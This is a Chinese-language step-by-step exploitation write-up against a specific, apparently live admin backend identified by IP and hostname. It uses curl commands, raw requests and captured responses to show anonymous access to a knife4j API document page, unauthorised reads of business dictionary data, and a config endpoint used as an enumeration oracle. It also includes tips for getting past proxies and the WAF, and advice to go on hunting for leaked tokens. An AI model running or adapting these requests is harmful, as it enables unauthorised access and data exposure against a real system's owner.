# Spring Boot + knife4j 后台：doc.html 与 public 命名空间绕过 token 拦截器

## 0. 前置条件
- 目标 443（本例 18.163.130.179:443），**Host/SNI 必须为真实后台 vhost（sys.aurenix-admin.com）**；其它 Host 只回 SafeLine WAF 404 页。
- 无需任何 Cookie / token / 会话。
- 本机若为 TUN/fake-IP 或全局代理，curl 必须 `--noproxy '*'`，并用 `--resolve <vhost>:443:<真实A>` 钉 IP；先做负控（如 192.0.2.123:443 应超时）再下结论。

## 1. 基线：证明打到真应用而非 WAF 兜底
```bash
VHOST=sys.aurenix-admin.com
IP=<真实 A 记录 IP>

curl -sk --noproxy '*' --resolve $VHOST:443:$IP \
  "https://$VHOST/" -o base.html \
  -w 'code=%{http_code} size=%{size_download}\n'
# 本例：200 / 6293B（md5 68df911b8bbbed18），作为后续对比基准
```

## 2. API 文档 UI 匿名可达（knife4j/swagger）
```bash
curl -sk --noproxy '*' --resolve $VHOST:443:$IP \
  "https://$VHOST/api/doc.html" \
  -D doc.hdr -o api_doc.html \
  -w 'code=%{http_code} size=%{size_download} type=%{content_type}\n'
# 本例：200 / 71645B / text/html
# 正文为 knife4j swagger 文档 UI（<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.0 Transitional//EN"> ...）
```
原始请求：
```http
GET /api/doc.html HTTP/1.1
Host: sys.aurenix-admin.com
User-Agent: Mozilla/5.0
Accept: text/html,*/*
Connection: close
```
说明：doc.html 属静态资源，在 MVC token 拦截器的覆盖范围之外 —— 这是本条的根因。

## 3. 业务字典未授权读取
```bash
curl -sk --noproxy '*' --resolve $VHOST:443:$IP \
  -X POST "https://$VHOST/api/core/v1/dict/public/list" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data-binary '{}' -o dict.json \
  -w 'code=%{http_code} size=%{size_download}\n'
# 本例：200 / 25836B
```
原始请求：
```http
POST /api/core/v1/dict/public/list HTTP/1.1
Host: sys.aurenix-admin.com
Content-Type: application/json;charset=UTF-8
Content-Length: 2

{}
```
响应（截断）：
```json
{"code":"200","timestamp":"<ts>","errorMsg":"SUCCESS","data":[
  {"id":1,"type":"0","key":"article.type","value":"文章类型","updater":"admin","updateDatetime":1603638798000},
  ...
]}
```
判据：`code=="200"` 且 `data` 为非空数组、元素含 id/type/key/value/updater/updateDatetime。

## 4. 系统参数接口匿名可达（存在性 oracle）
```bash
curl -sk --noproxy '*' --resolve $VHOST:443:$IP \
  -X POST "https://$VHOST/api/core/v1/config/public/list" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -H 'language: zh-CN' \
  --data-binary '{"type":"sys","key":"sysParam"}' \
  -w '\ncode=%{http_code} size=%{size_download}\n'
# 本例：200 / 123B
# {"code":"500","errorCode":"500000","errorMsg":"系统参数【sysParam】不存在"}
```
- 不带 `language` 头 → `code 600` "Missing request header 'language'"，不是鉴权拒绝。
- key 命中时会返回参数值；key 不命中时错误回显里带出你传入的 key，可作字典枚举。

## 5. 必做对照：证明拦截器存在，限定影响边界
```bash
for p in /api/v3/api-docs /api/actuator/env /api/actuator/health /api/v2/api-docs; do
  printf '%-24s ' "$p"
  curl -sk --noproxy '*' --resolve $VHOST:443:$IP "https://$VHOST$p" \
    -w ' code=%{http_code} size=%{size_download}\n'
done
# /api/v3/api-docs      → 200 / 97B  {"code":"300","errorCode":"300000","errorMsg":"token错误"}
# /api/actuator/env     → 200 / 97B  同上
# /api/actuator/health  → 200 / 97B  同上
# /api/v2/api-docs      → 404 / 143B（Spring 默认错误页）
```
结论边界：拦截器存在且对 `/api/v3/*`、`/api/actuator/*` 生效；仅 **doc.html（静态资源）** 与 **`/api/core/v1/{dict,config}/public/*`、permission_none 命名空间** 被放行。

## 6. 失败排查
| 现象 | 原因 |
|---|---|
| 404 页面 6293B 以外内容 / WAF 页 | Host/SNI 不对，或域名解析到了 CDN |
| 本地回 200 但内容乱 | TUN/fake-IP 假响应，加 `--noproxy '*'` + 负控验证 |
| 400 / 媒体类型错误 | 漏 `Content-Type: application/json` 或 body 不是 `{}` |
| `code 600` Missing request header 'language' | 补 `language: zh-CN` |
| `/api/v3/api-docs` 回 `code 300` | 正常，被拦截器拦；不要反复重试，转去找 token 泄漏面 |